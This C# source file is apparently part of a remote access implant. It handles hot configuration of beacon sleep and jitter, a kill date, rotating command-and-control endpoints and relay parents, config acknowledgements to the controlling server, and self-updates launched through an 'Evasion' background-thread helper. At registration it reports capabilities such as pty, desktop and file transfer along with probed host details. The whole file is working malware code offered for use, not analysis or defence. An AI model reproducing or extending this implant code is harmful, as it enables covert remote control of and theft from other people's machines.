// 运行时热配置（F9）、自适应节律状态（F3）与端点调度桥接（F2）。
// 所有可变配置都在 Agent 实例内；编译期 Cfg 只作为初始值。
using System;
using System.Collections;
using System.Collections.Generic;
using System.Globalization;
using System.Threading;

namespace Yj
{
    public partial class Agent
    {
        readonly object _cfgLock = new object();
        public Rhythm Rhyth;
        public EndpointPool EpPool;
        public volatile bool ForceReconnect = false;
        string KillDate = Cfg.KillDate ?? "";
        int _cfgSeq = 0;
        Dictionary<string, object> _statePatch = new Dictionary<string, object>();
        Dictionary<string, object> _rhythmPolicy = new Dictionary<string, object>();
        volatile Endpoint _curEndpoint;
        byte[] _pskCache;
        int _idleCount = 0;
        long _lastTaskTicks = DateTime.UtcNow.Ticks;
        double _lastDelay = 0;
        readonly object _delayLock = new object();
        readonly Random _jitterRng = new Random();

        void InitRuntime()
        {
            lock (_cfgLock)
            {
                Sleep = Math.Max(1, Math.Min(86400, Cfg.Sleep));
                Jitter = Math.Max(0, Math.Min(90, Cfg.Jitter));
                KillDate = Cfg.KillDate ?? "";
                _rhythmPolicy = new Dictionary<string, object>();
                try
                {
                    Dictionary<string, object> emb = MiniJson.Parse(Cfg.RhythmJson) as Dictionary<string, object>;
                    if (emb != null) _rhythmPolicy = StripBase(emb);
                }
                catch (Exception) { }
                _statePatch = new Dictionary<string, object>();
                _cfgSeq = 0;
                _pskCache = null;
                try
                {
                    byte[] pub = Convert.FromBase64String(Cfg.ServerPubB64);
                    byte[] token = Convert.FromBase64String(Cfg.BuildTokenB64);
                    _pskCache = Proto.DerivePsk(pub, token);
                }
                catch (Exception) { }
                EpPool = new EndpointPool(ApplyMeshEndpoints(EndpointConfig.FromEmbedded(Cfg.Endpoints)));
                Rhyth = new Rhythm(Sleep, Jitter, _rhythmPolicy);
                if (_pskCache != null)
                {
                    long seq = 0;
                    Dictionary<string, object> saved = RuntimeStore.Load(_pskCache, Cfg.BuildIdB64, out seq);
                    if (saved != null)
                    {
                        Dictionary<string, object> applied, rejected;
                        applied = ValidatePatch(saved, out rejected);
                        if (applied.Count > 0)
                        {
                            ApplyValidatedLocked(applied);
                            RememberAppliedLocked(applied);
                        }
                        _cfgSeq = (int)Math.Max(0L, Math.Min((long)int.MaxValue, seq));
                    }
                }
                Rhyth = new Rhythm(Sleep, Jitter, _rhythmPolicy);
                Rhyth.Update(Sleep, Jitter);
            }
        }

        static Dictionary<string, object> StripBase(Dictionary<string, object> block)
        {
            var d = new Dictionary<string, object>();
            if (block == null) return d;
            foreach (KeyValuePair<string, object> kv in block)
            {
                if (kv.Key == "sleep" || kv.Key == "jitter") continue;
                d[kv.Key] = kv.Value;
            }
            return d;
        }

        static List<object> EndpointsToRaw(List<Endpoint> eps)
        {
            var list = new List<object>();
            foreach (Endpoint e in eps) list.Add(e.ToDictionary());
            return list;
        }

        void ApplyValidatedLocked(Dictionary<string, object> applied)
        {
            if (applied.ContainsKey("sleep"))
            {
                long n;
                if (RuntimeStore.TryLong(applied["sleep"], out n)) Sleep = (int)n;
            }
            if (applied.ContainsKey("jitter"))
            {
                long n;
                if (RuntimeStore.TryLong(applied["jitter"], out n)) Jitter = (int)n;
            }
            if (applied.ContainsKey("sleep") || applied.ContainsKey("jitter") ||
                applied.ContainsKey("rhythm"))
            {
                // 先构造再 Update：构造时 rhythm 块可带 sleep/jitter（块优先），
                // 随后 Update 把最终值锁进 Rhythm 字段。
                bool hasRhythm = applied.ContainsKey("rhythm");
                Dictionary<string, object> block = hasRhythm
                    ? MergePolicy(_rhythmPolicy, (Dictionary<string, object>)applied["rhythm"]) : _rhythmPolicy;
                Rhythm tmp = new Rhythm(Sleep, Jitter, block);
                Sleep = tmp.Sleep;
                Jitter = tmp.Jitter;
                if (hasRhythm) _rhythmPolicy = StripBase(block);
                Rhyth = new Rhythm(Sleep, Jitter, _rhythmPolicy);
                Rhyth.Update(Sleep, Jitter);
            }
            if (applied.ContainsKey("kill_date"))
                KillDate = applied["kill_date"] == null ? "" : Convert.ToString(applied["kill_date"]);
            if (applied.ContainsKey("relay_parents") || applied.ContainsKey("parent_candidates"))
            {
                object raw = applied.ContainsKey("relay_parents") ? applied["relay_parents"] : applied["parent_candidates"];
                SetMeshRuntimeParents(raw);
                if (!applied.ContainsKey("endpoints"))
                {
                    object prevEps = _statePatch.ContainsKey("endpoints") ? _statePatch["endpoints"] : null;
                    List<Endpoint> baseE = prevEps != null ? EndpointConfig.FromRawList(prevEps)
                                                          : EndpointConfig.FromEmbedded(Cfg.Endpoints);
                    EpPool.Update(ApplyMeshEndpoints(baseE));
                }
            }
            if (applied.ContainsKey("endpoints"))
            {
                List<Endpoint> eps = EndpointConfig.FromRawList(applied["endpoints"]);
                if (eps.Count > 0) EpPool.Update(ApplyMeshEndpoints(eps));
            }
        }

        static Dictionary<string, object> CopyDict(Dictionary<string, object> src)
        {
            var d = new Dictionary<string, object>();
            if (src != null) foreach (KeyValuePair<string, object> kv in src) d[kv.Key] = kv.Value;
            return d;
        }

        static Dictionary<string, object> MergePolicy(Dictionary<string, object> baseD, Dictionary<string, object> patch)
        {
            Dictionary<string, object> outD = CopyDict(baseD);
            if (patch == null) return outD;
            foreach (KeyValuePair<string, object> kv in patch)
            {
                Dictionary<string, object> pv = kv.Value as Dictionary<string, object>;
                Dictionary<string, object> bv = outD.ContainsKey(kv.Key)
                    ? outD[kv.Key] as Dictionary<string, object> : null;
                if (pv != null && bv != null) outD[kv.Key] = MergePolicy(bv, pv);
                else outD[kv.Key] = kv.Value;
            }
            return outD;
        }

        void RememberAppliedLocked(Dictionary<string, object> applied)
        {
            foreach (KeyValuePair<string, object> kv in applied)
            {
                if (kv.Key == "rhythm") continue;
                _statePatch[kv.Key] = kv.Value;
            }
            if (applied.ContainsKey("sleep") || applied.ContainsKey("jitter") ||
                applied.ContainsKey("rhythm"))
            {
                _statePatch["sleep"] = (long)Sleep;
                _statePatch["jitter"] = (long)Jitter;
                _statePatch["rhythm"] = CopyDict(_rhythmPolicy);
            }
        }

        void SaveStateLocked()
        {
            if (_pskCache == null) return;
            try { RuntimeStore.Save(_pskCache, Cfg.BuildIdB64, (long)_cfgSeq, _statePatch); }
            catch (Exception) { }
        }

        /// <summary>逐键校验；非法/未知键互不影响。endpoints 保存为规范化字典列表。</summary>
        public static Dictionary<string, object> ValidatePatch(object patchObj, out Dictionary<string, object> rejected)
        {
            var applied = new Dictionary<string, object>();
            rejected = new Dictionary<string, object>();
            if (patchObj == null) return applied;
            Dictionary<string, object> patch = patchObj as Dictionary<string, object>;
            if (patch == null)
            {
                rejected["patch"] = "invalid";
                return applied;
            }
            foreach (KeyValuePair<string, object> kv in patch)
            {
                string k = kv.Key;
                object v = kv.Value;
                try
                {
                    if (k == "sleep")
                    {
                        long n;
                        if (!RuntimeStore.TryLong(v, out n) || n < 1 || n > 86400) rejected[k] = "invalid";
                        else applied[k] = n;
                    }
                    else if (k == "jitter")
                    {
                        long n;
                        if (!RuntimeStore.TryLong(v, out n) || n < 0 || n > 90) rejected[k] = "invalid";
                        else applied[k] = n;
                    }
                    else if (k == "kill_date")
                    {
                        string s = v == null ? "" : (v as string);
                        if (s == null) { rejected[k] = "invalid"; continue; }
                        if (s.Length > 0)
                        {
                            DateTime dt;
                            if (!DateTime.TryParseExact(s, "yyyy-MM-dd", CultureInfo.InvariantCulture,
                                    DateTimeStyles.None, out dt))
                            {
                                rejected[k] = "invalid";
                                continue;
                            }
                        }
                        applied[k] = s;
                    }
                    else if (k == "rhythm")
                    {
                        Dictionary<string, object> rb = v as Dictionary<string, object>;
                        if (rb == null) rejected[k] = "invalid";
                        else applied[k] = CopyDict(rb);
                    }
                    else if (k == "endpoints")
                    {
                        IList raw = v as IList;
                        if (raw == null || raw.Count == 0) { rejected[k] = "invalid"; continue; }
                        List<Endpoint> eps = EndpointConfig.FromRawList(raw);
                        if (eps.Count == 0) rejected[k] = "invalid";
                        else applied[k] = EndpointsToRaw(eps);
                    }
                    else if (k == "relay_parents" || k == "parent_candidates")
                    {
                        IList raw = v as IList;
                        if (raw == null) rejected[k] = "invalid";
                        else applied[k] = raw;
                    }
                    else if (k == "user_agent" || k == "uri_poll" || k == "chaos")
                    {
                        rejected[k] = "not_supported";
                    }
                    else
                    {
                        rejected[k] = "unknown";
                    }
                }
                catch (Exception) { rejected[k] = "invalid"; }
            }
            return applied;
        }

        Dictionary<string, object> BuildConfigAck(long seq, Dictionary<string, object> applied,
                                                     Dictionary<string, object> rejected)
        {
            List<string> keys = new List<string>(applied.Keys);
            keys.Sort(StringComparer.Ordinal);
            var ak = new List<object>();
            foreach (string k in keys) ak.Add(k);
            Dictionary<string, object> current;
            lock (_cfgLock)
            {
                current = new Dictionary<string, object>();
                current["sleep"] = (long)Sleep;
                current["jitter"] = (long)Jitter;
                current["rhythm"] = Rhyth.ToDictionary();
                current["kill_date"] = KillDate;
            }
            var ack = new Dictionary<string, object>();
            ack["event"] = "config_ack";
            ack["seq"] = seq;
            ack["applied"] = ak;
            ack["rejected"] = CopyDict(rejected);
            ack["restart_required"] = new List<object>();
            ack["current"] = current;
            return ack;
        }

        void HandleControl(Dictionary<string, object> body)
        {
            if (body == null) return;
            string action = body.ContainsKey("action") && body["action"] != null
                ? Convert.ToString(body["action"]) : "";
            long seq = 0;
            if (body.ContainsKey("seq")) RuntimeStore.TryLong(body["seq"], out seq);
            if (seq < 0) seq = 0;
            if (action == "config")
            {
                object patchObj = body.ContainsKey("patch") ? body["patch"] : null;
                bool forceReconnect = false;
                object fr;
                if (body.TryGetValue("force_reconnect", out fr))
                {
                    if (fr is bool) forceReconnect = (bool)fr;
                    else forceReconnect = Rhythm.ToDouble(fr, 0) != 0;
                }
                Dictionary<string, object> applied, rejected;
                bool reconnect = false;
                lock (_cfgLock)
                {
                    if (seq != 0 && seq <= _cfgSeq) return;   // 重复/过期控制幂等忽略
                    applied = ValidatePatch(patchObj, out rejected);
                    string oldId = _curEndpoint != null ? _curEndpoint.Id : null;
                    ApplyValidatedLocked(applied);
                    if (seq != 0) _cfgSeq = (int)Math.Min((long)int.MaxValue, seq);
                    RememberAppliedLocked(applied);
                    SaveStateLocked();
                    bool removed = oldId != null && applied.ContainsKey("endpoints") &&
                                   EpPool.Find(oldId) == null;
                    reconnect = forceReconnect || removed;
                }
                Dictionary<string, object> ack = BuildConfigAck(seq, applied, rejected);
                // 先把回执写出去，再断开旧端点；反序会导致 endpoints 热更新
                // 永远收不到 config_ack（回执写在已关闭的 transport 上）。
                SendEvent(ack);
                if (reconnect) RequestReconnect();
                else
                {
                    try { SleepGate.Set(); } catch (Exception) { }
                }
            }
            else if (action == "wake")
            {
                try { SleepGate.Set(); } catch (Exception) { }
                var ack = new Dictionary<string, object>();
                ack["event"] = "wake_ack";
                ack["seq"] = seq;
                SendEvent(ack);
            }
            else if (action == "update")
            {
                bool ib = false;
                object ibv;
                if (body.TryGetValue("inband", out ibv))
                    try { ib = Convert.ToBoolean(ibv); } catch (Exception) { ib = false; }
                if (ib) HandleUpdateCommand(body);
                else
                {
                    var th = Evasion.Bg(delegate () { HandleUpdateCommand(body); }, "yj-up");
                    th.Start();
                }
            }
            else if (action == "update_chunk") HandleUpdateChunk(body);
        }

        void RequestReconnect()
        {
            // 只置标志并唤醒等待：主循环（或当前 beacon 轮次返回后）会
            // 自己退出循环、在 finally 里有序关闭旧连接。若在 reader
            // 线程里直接 Close，TCP 上刚写出的 config_ack 可能被 RST 冲掉。
            ForceReconnect = true;
            try { SleepGate.Set(); } catch (Exception) { }
        }

        void SendEvent(Dictionary<string, object> body)
        {
            try
            {
                byte[] env = Proto.Envelope(Proto.MSG_EVENT, body, 0);
                if (Tr is TcpTransport)
                {
                    ((TcpTransport)Tr).SendFrame(env);
                }
                else if (Tr != null)
                {
                    List<Dictionary<string, object>> resp = Tr.Roundtrip(env);
                    if (resp != null)
                        foreach (Dictionary<string, object> e in resp)
                        {
                            try { HandleEnv(e); } catch (Exception) { }
                        }
                }
            }
            catch (Exception ex) { Log("event: " + ex.GetType().Name + ": " + ex.Message); }
        }

        void ApplyRegisterAck(Dictionary<string, object> body)
        {
            bool changed = false;
            lock (_cfgLock)
            {
                long n;
                object o;
                if (body.TryGetValue("sleep", out o) && RuntimeStore.TryLong(o, out n) &&
                    n >= 1 && n <= 86400) { Sleep = (int)n; changed = true; }
                if (body.TryGetValue("jitter", out o) && RuntimeStore.TryLong(o, out n) &&
                    n >= 0 && n <= 90) { Jitter = (int)n; changed = true; }
                if (body.TryGetValue("rhythm", out o))
                {
                    Dictionary<string, object> rb = o as Dictionary<string, object>;
                    if (rb != null)
                    {
                        Rhythm tmp = new Rhythm(Sleep, Jitter, rb);
                        Sleep = tmp.Sleep;
                        Jitter = tmp.Jitter;
                        _rhythmPolicy = StripBase(rb);
                        changed = true;
                    }
                }
                if (changed)
                {
                    Rhyth = new Rhythm(Sleep, Jitter, _rhythmPolicy);
                    Rhyth.Update(Sleep, Jitter);
                }
            }
            if (changed) { try { SleepGate.Set(); } catch (Exception) { } }
            TryAdaptivePlan(body);
        }

        /// <summary>命令 sleep 回写运行实例（不持久化，语义同 Python cmd_sleep）。</summary>
        public bool SetSleepJitter(int ns, int nj)
        {
            bool changed = false;
            lock (_cfgLock)
            {
                if (ns > 0 && ns <= 86400) { Sleep = ns; changed = true; }
                if (nj >= 0 && nj <= 90) { Jitter = nj; changed = true; }
                if (changed)
                {
                    Rhyth = new Rhythm(Sleep, Jitter, _rhythmPolicy);
                    Rhyth.Update(Sleep, Jitter);
                }
            }
            try { SleepGate.Set(); } catch (Exception) { }
            return changed;
        }

        public Rhythm CurrentRhythm
        {
            get { lock (_cfgLock) return Rhyth; }
        }

        public bool IsExpired()
        {
            string kd;
            lock (_cfgLock) kd = KillDate ?? "";
            if (kd.Length == 0) return false;
            return DateTime.Now.ToString("yyyy-MM-dd", CultureInfo.InvariantCulture)
                .CompareTo(kd) > 0;
        }

        public Endpoint CurrentEndpoint
        {
            get { return _curEndpoint; }
        }

        void ResetActivity()
        {
            Interlocked.Exchange(ref _idleCount, 0);
            Interlocked.Exchange(ref _lastTaskTicks, DateTime.UtcNow.Ticks);
        }

        int SessionIdle()
        {
            long last = Interlocked.Read(ref _lastTaskTicks);
            double elapsed = (DateTime.UtcNow.Ticks - last) / (double)TimeSpan.TicksPerSecond;
            if (elapsed >= Math.Max(1, Sleep)) return Interlocked.Increment(ref _idleCount);
            Interlocked.Exchange(ref _idleCount, 0);
            return 0;
        }

        int GetIdle() { return Interlocked.CompareExchange(ref _idleCount, 0, 0); }
        void SetIdle(int v) { Interlocked.Exchange(ref _idleCount, v); }

        void SetLastDelay(double d)
        {
            lock (_delayLock) _lastDelay = d;
        }

        double GetLastDelay()
        {
            lock (_delayLock) return _lastDelay;
        }

        void WaitRuntime(double seconds)
        {
            if (seconds <= 0) return;
            double ms = seconds * 1000.0;
            if (ms > int.MaxValue) ms = int.MaxValue;
            SleepGate.WaitOne((int)ms, false);
        }

        int ReadTimeoutSeconds(double boundSeconds)
        {
            double sec = boundSeconds * 3.0 + 60.0;
            if (sec < 180.0) sec = 180.0;
            if (sec > 259200.0) sec = 259200.0;
            return (int)sec;
        }

        void ShortJitterWait()
        {
            int ms;
            lock (_jitterRng) ms = 500 + _jitterRng.Next(1500);
            WaitRuntime(ms / 1000.0);
        }

        Dictionary<string, object> RegisterExtras()
        {
            var d = new Dictionary<string, object>();
            var caps = new List<object>();
            caps.Add("adaptive");
            caps.Add("desktop");
            caps.Add("endpoints");
            caps.Add("hotcfg");
            caps.Add("pty");
            caps.Add("rhythm");
            caps.Add("xfer");
            caps.Add("update");
            d["caps"] = caps;
            Rhythm r = CurrentRhythm;
            d["rhythm"] = r.Snapshot();
            double next = Math.Round(Math.Max(1.0, r.NextDelay(GetIdle())), 3);
            d["next"] = next;
            Endpoint ep = _curEndpoint;
            var es = new Dictionary<string, object>();
            if (ep != null)
            {
                es["id"] = ep.Id;
                es["transport"] = ep.Transport;
                es["host"] = ep.Host;
                es["port"] = (long)ep.Port;
            }
            d["endpoint"] = es;
            d["env"] = EnvProbe.Collect();
            d["auto_ops_level"] = Cfg.AutoOpsLevel;
            d["relay"] = MeshRelayInfo();
            if (!string.IsNullOrEmpty(Program.UpdatedFrom)) d["updated_from"] = Program.UpdatedFrom;
            return d;
        }
    }
}
